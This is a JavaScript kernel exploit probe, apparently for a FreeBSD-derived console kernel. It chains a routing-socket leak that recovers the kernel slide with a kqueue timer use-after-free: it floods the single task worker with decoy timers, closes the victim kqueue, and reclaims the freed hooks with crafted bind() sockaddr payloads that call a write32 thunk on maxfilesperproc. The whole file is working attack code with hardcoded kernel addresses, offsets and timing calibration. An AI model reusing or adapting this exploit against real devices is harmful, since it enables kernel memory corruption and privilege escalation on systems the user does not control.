// probe436 — deterministic EVFILT hook reclaim via a decoy backlog.
//
// All previous post-fire closes failed because the single SceFastTaskq worker
// drained the victim tasks during close(). The allocator audit then showed the
// reclaim is a hot-fraction lottery. Both are fixed by making *every* freed
// victim hook still own a queued task:
//
//   1. arm 600 decoy -15 timers with a common expiry T_d = armD_end+100us;
//      they fire while the victim arm runs and flood the single worker FIFO.
//   2. arm 400 victim timers with T_v = armV_end+100us (~0.9 ms after T_d).
//   3. sleep 250 us so all victims have fired and queued behind the decoys.
//   4. close(kqV): frees all 400 hooks while their tasks are still queued.
//   5. 30 bind(120) payloads reclaim from the victim buckets (whole haystack
//      is hot, so any of the 30 works).
//   6. poll(pfds,0x401,0): -1/EINVAL iff write32(maxfilesperproc,1) landed.
//
// Payload at hook offsets: +0x50=1 (ta_pending/esi), +0x58=write32 thunk
// (CFI-valid), +0x60=maxfilesperproc (rdi).
//
// Rounds: 0 kqueues/sockets | 1 RTM leak | 2 calibrate + baseline |
//         3 armD+armV+closeV+30 binds | 4 wait+poll | 5 late poll
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socket: 97, bind: 104, write: 4, recvfrom: 29, nanosleep: 240, poll: 209 };
const CLOCK_MONOTONIC = 4;
const KD = 600, KV = 400, N_BIND = 30;
const BASE_NS = 100000, CAL_NS = 200000, WAKE_NS = 250000;
const P436_SCG = 0xffffffff83b5c310n, P436_RET180 = 0xffffffff80d08650n;
const P436_THUNK0 = 0xffffffff80472868n, P436_MAXF0 = 0xffffffff83b60428n;
let chD = 0, tsD = 0, chV = 0, tsV = 0, sa = 0;
let opt = 0, rtmts = 0, sleep100 = 0, wakeTs = 0, pfds = 0, clk0 = 0, clk1 = 0;
let kqA = -1, kqD = -1, kqV = -1, rtmFd = -1, bsock = -1;
let aNs = 1000, calOk = -1, leakOk = 0, P436_SLIDE = 0x5e220000n, rtmRecv = -2;
let armD = -2, armV = -2, clsV = -2;
let basePoll = -2, baseErr = -1, postPoll = -2, postErr = -1, latePoll = -2, lateErr = -1;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function buildBurst(count, tsBase, chBase, ident0) {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < count; i++) {
    let d = BASE_NS + (count - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsBase + i * 16, 0, frac64(d));
  }
  fillkev(chBase, count, ident0, 0);
  for (let i = 0; i < count; i++) write64(chBase + i * 0x20 + 0x10, tsBase + i * 16);
}
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(chD + i, 0);
  write16(chD + 0, 0x1f0);
  write8(chD + 2, 5); write8(chD + 3, 4);
  write32(chD + 12, 0x41); write32(chD + 20, 0x1234);
  write8(chD + 0x98, 0x58); write8(chD + 0x99, 2);
  write32(chD + 0x9c, 0x0100007f);
  write8(chD + 0xf0, 0xff); write8(chD + 0xf1, 28);
}
function buildFakeSa() {
  const thunk = P436_THUNK0 + P436_SLIDE;
  const target = P436_MAXF0 + P436_SLIDE;
  for (let i = 0; i < 120; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, 2);
  write8(sa + 2, 0); write8(sa + 3, 80);
  write8(sa + 4, 192); write8(sa + 5, 0); write8(sa + 6, 2); write8(sa + 7, 1);
  write16(sa + 0x50, 1);
  write64(sa + 0x58, thunk);
  write64(sa + 0x60, target);
}
function buildPfds() {
  for (let i = 0; i < 0x401; i++) { write32(pfds + i * 8, 0xffffffff); write32(pfds + i * 8 + 4, 0); }
}
function poc_prepare() {
  chD = malloc(KD * 0x20); tsD = malloc(KD * 16);
  chV = malloc(KV * 0x20); tsV = malloc(KV * 16);
  sa = malloc(120);
  opt = malloc(16); rtmts = malloc(16); sleep100 = malloc(16); wakeTs = malloc(16); pfds = malloc(0x401 * 8);
  clk0 = malloc(16); clk1 = malloc(16);
  write32(opt, 5);
  write64(rtmts, 0n); write64(rtmts + 8, 10000000n);
  write64(sleep100, 0n); write64(sleep100 + 8, 100000000n);
  write64(wakeTs, 0n); write64(wakeTs + 8, BigInt(WAKE_NS));
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqV' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [17, 3, 0], tag: 'rtm' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'bsock' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    writeRtmMsg();
    return [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [rtmFd, 0xffff, 0x20, opt, 16], tag: 'rtmsopt' },
      { rax: SYS.write, address: t.syscall_wrapper, args: [rtmFd, chD, 0x1f0], tag: 'rtmwrite' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [rtmts, 0], tag: 'rtmsleep' },
      { rax: SYS.recvfrom, address: t.syscall_wrapper, args: [rtmFd, chD + 0x400, 0x1000, 0, 0, 0], tag: 'rtmrecv' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [rtmFd], tag: 'rtmclose' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    // calibrate with KV entries at a 200 us deadline
    for (let i = 0; i < KV; i++) setTs(tsV + i * 16, 0, frac64(CAL_NS));
    fillkev(chV, KV, 0x1000, 0);
    for (let i = 0; i < KV; i++) write64(chV + i * 0x20 + 0x10, tsV + i * 16);
    buildPfds();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, chV, KV, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 0x401, 0], tag: 'basePoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    buildBurst(KD, tsD, chD, 0xa000);
    buildBurst(KV, tsV, chV, 0x1000);
    buildFakeSa();
    const c = [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, chD, KD, 0, 0, 0], tag: 'armD' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqV, chV, KV, 0, 0, 0], tag: 'armV' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [wakeTs, 0], tag: 'waitV' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqV], tag: 'closeV' }];
    for (let i = 0; i < N_BIND; i++) c.push({ rax: SYS.bind, address: t.syscall_wrapper, args: [bsock, sa, 120], tag: 'bind' + i });
    c.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c;
  }
  if (R === 4) return [
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep100, 0], tag: 'wait' },
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 0x401, 0], tag: 'postPoll' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  return [
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 0x401, 0], tag: 'latePoll' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqD = num(v[2]); kqV = num(v[3]); rtmFd = num(v[4]); bsock = num(v[5]);
    return false;
  }
  if (R === 1) {
    rtmRecv = num(v[4]);
    try {
      const a = BigInt.asUintN(64, read64(chD + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(chD + 0x400 + 0x180));
      const s1 = a - P436_SCG, s2 = b - P436_RET180;
      const ok = (x) => x >= 0n && x < 0x80000000n;
      if (ok(s1) && s1 === s2) { P436_SLIDE = s1; leakOk = 1; }
      beacon('P436L', `recv=${rtmRecv}|slide=0x${P436_SLIDE.toString(16)}|ok=${leakOk}`);
    } catch (x) { leakOk = 0; beacon('P436L', `recv=${rtmRecv}|fail`); }
    return false;
  }
  if (R === 2) {
    basePoll = num(v[5]); baseErr = errnoAt(v[6]);
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1 = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1 - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / KV; calOk = 1; } else calOk = 0;
    } catch (x) { calOk = -1; }
    beacon('P436CAL', `ok=${calOk}|a=${aNs.toFixed(2)}ns|base=${basePoll}/${baseErr}`);
    return false;
  }
  if (R === 3) {
    armD = num(v[1]); armV = num(v[2]); clsV = num(v[4]);
    beacon('P436H', `armD=${armD}|armV=${armV}|closeV=${clsV}|KD=${KD}|KV=${KV}|binds=${N_BIND}|leak=${leakOk}|slide=0x${P436_SLIDE.toString(16)}`);
    return false;
  }
  if (R === 4) { postPoll = num(v[2]); postErr = errnoAt(v[3]); }
  else { latePoll = num(v[1]); lateErr = errnoAt(v[2]); }
  beacon('P436P' + R, `ret=${R === 4 ? postPoll : latePoll}|err=${R === 4 ? postErr : lateErr}`);
  return false;
}
function poc_finish() {
  beacon('P436', `leak=${leakOk}|slide=0x${P436_SLIDE.toString(16)}|a=${aNs.toFixed(1)}|armD=${armD}|armV=${armV},${clsV}|base=${basePoll}/${baseErr}|post=${postPoll}/${postErr}|late=${latePoll}/${lateErr}`);
}
